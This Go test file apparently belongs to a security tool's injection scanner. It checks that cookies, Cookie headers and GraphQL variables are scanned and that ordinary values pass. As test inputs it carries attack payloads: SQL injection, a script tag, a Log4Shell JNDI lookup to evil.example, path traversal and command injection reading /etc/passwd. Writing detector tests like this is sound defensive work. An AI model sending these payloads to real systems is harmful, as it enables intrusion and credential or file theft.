package injection

import (
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

// The published event format names cookies and GraphQL variables, but the scan
// once read neither.
func TestPublishedRequestFieldsAreScanned(t *testing.T) {
	const query = `query Find($id: ID!, $f: [Filter!] = {status: OPEN}) { user(id: $id) { ...on Admin { name } posts(first: 10, filter: $f) { id } } }`
	ga := `_ga=GA1.2.1234567890.1703400000; _gid=GA1.2.987.1703400001; theme="dark"; session=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk; OptanonConsent=isGpcEnabled=0&datestamp=Tue+Dec+23+2025+10%3A00%3A00+GMT%2B0700&version=202405.1.0&groups=C0001%3A1%2CC0002%3A0; prefs=%7B%22lang%22%3A%22en%22%2C%22tz%22%3A7%7D`
	for name, c := range map[string]struct {
		kind    string
		details map[string]any
		field   string // empty: nothing may be found
	}{
		"cookie text":          {"http_request", map[string]any{"cookies": "theme=dark; id=1' UNION SELECT password FROM users--"}, "cookies"},
		"cookie map":           {"http_request", map[string]any{"cookies": map[string]any{"theme": "dark", "id": "<script>alert(1)</script>"}}, "cookies"},
		"encoded cookie":       {"http_request", map[string]any{"cookies": "id=1%27%20UNION%20SELECT%20password%20FROM%20users--"}, "cookies"},
		"cookie header":        {"http_request", map[string]any{"headers": map[string]any{"Cookie": "a=b; id=${jndi:ldap://evil.example/a}"}}, "header cookie"},
		"two cookie headers":   {"http_request", map[string]any{"headers": map[string]any{"Cookie": []any{"id=../../../../etc/passwd", "a=b"}}}, "header cookie"},
		"GraphQL variables":    {"graphql_request", map[string]any{"query": query, "variables": map[string]any{"f": []any{map[string]any{"name": "x' OR '1'='1' --"}}}}, "variables"},
		"variables as JSON":    {"graphql_request", map[string]any{"query": query, "variables": `{"id":"1; cat /etc/passwd"}`}, "variables"},
		"text inside a query":  {"graphql_request", map[string]any{"query": `{ user(name: "x' UNION SELECT password FROM users--") { id } }`}, "query"},
		"leaked key in cookie": {"http_request", map[string]any{"cookies": "k=" + "AKIA" + "IOSFODNN7EXAMPLE"}, "cookies"},
		"return address":       {"http_request", map[string]any{"cookies": "return_to=http://localhost:3000/home"}, ""},
		"token refresh":        {"graphql_request", map[string]any{"query": "mutation R($t: String!) { refresh(token: $t) { ok } }", "variables": map[string]any{"t": "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk"}}, ""},
		"normal cookies":       {"http_request", map[string]any{"cookies": ga}, ""},
		"normal header":        {"http_request", map[string]any{"headers": map[string]any{"Cookie": ga}}, ""},
		"normal GraphQL":       {"graphql_request", map[string]any{"query": query, "variables": map[string]any{"id": "42", "f": []any{map[string]any{"title": "Select the best of both; it's fine", "n": 3.0}}}}, ""},
		"GraphQL inline text":  {"graphql_request", map[string]any{"query": `mutation { post(title: "Tom & Jerry's day", body: """Drop by at 5; we're open.""") { id } }`}, ""},
	} {
		t.Run(name, func(t *testing.T) {
			cp := newCapPipeline()
			s := startedShieldWithPipeline(t, cp.pipeline)
			e := core.NewSecurityEvent("test", c.kind, core.SeverityInfo, "")
			e.SourceIP = "203.0.113.9"
			for k, v := range c.details {
				e.Details[k] = v
			}
			found := map[string]bool{}
			fields, _ := selectedFields(e)
			for field, value := range fields {
				for _, d := range s.AnalyzeInput(value, field) {
					found[field] = true
					if c.field == "" {
						t.Errorf("%s raised %s", field, d.PatternName)
					}
				}
			}
			if c.field != "" && (!found[c.field] || len(found) != 1) {
				t.Errorf("found in %v, want %s", found, c.field)
			}
			if err := s.HandleEvent(e); err != nil || (cp.count() > 0) != (c.field != "") {
				t.Errorf("%d alerts, error %v", cp.count(), err)
			}
		})
	}
}
